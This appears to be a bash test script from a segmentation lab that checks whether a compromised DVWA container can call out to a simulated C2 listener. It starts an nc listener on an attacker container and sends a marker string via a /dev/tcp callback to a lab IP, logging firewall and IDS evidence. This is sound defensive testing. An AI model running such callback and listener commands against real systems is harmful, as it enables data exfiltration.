#!/usr/bin/env bash
# Independent scenario B — unauthorized egress / exfiltration callback
# (maps to MITRE T1041, nftables rules tagged FWDROP-EGRESS). Isolates a
# different question from scenario A: if dvwa-app were fully compromised
# (webshell, reverse shell, whatever), could it call OUT toward the
# internet zone on its own initiative — e.g. to a C2 listener — rather
# than only being reachable FROM the internet zone on port 80? A
# defensible segmented design blocks this even though it never blocks
# inbound-then-reply traffic on an already-established connection (see
# `ct state established,related accept` in firewall/nftables/ruleset.nft —
# that rule is what makes the DVWA page itself load at all; this scenario
# tests a *new, app-zone-initiated* outbound connection, which is a
# different thing).
#
# Usage: ./scenario_egress.sh <t1|t2|t3>
set -uo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")"
source lib/common.sh "$@"

DIR="$(ensure_evidence_dir scenario_egress)"
RUN_LOG="$DIR/run.log"
: > "$RUN_LOG"

echo "Egress/exfiltration scenario against T=$TOPO ($TOPO_NAME) — $(date -u +%Y-%m-%dT%H:%M:%SZ)" | tee -a "$RUN_LOG"
snapshot_fw_counters "before" "$DIR/fw_counters_before.txt"

echo "\$ start a listener on attacker:9001 (simulated C2), 8s window" | tee -a "$RUN_LOG"
docker exec -d "$ATTACKER" timeout 8 nc -lvnp 9001

sleep 1
echo "\$ (from dvwa-app) attempt an outbound callback to attacker:9001" | tee -a "$RUN_LOG"
docker exec "$DVWA_APP" bash -c \
  'timeout 5 bash -c "echo LAB_EXFIL_TEST_STRING > /dev/tcp/172.20.0.10/9001" && echo RESULT=CALLBACK_SUCCEEDED || echo RESULT=CALLBACK_BLOCKED' \
  2>&1 | tee -a "$RUN_LOG"

snapshot_fw_counters "after" "$DIR/fw_counters_after.txt"
snapshot_suricata_alerts "$DIR/suricata_alerts_after.txt"
echo "Evidence written to: $DIR"
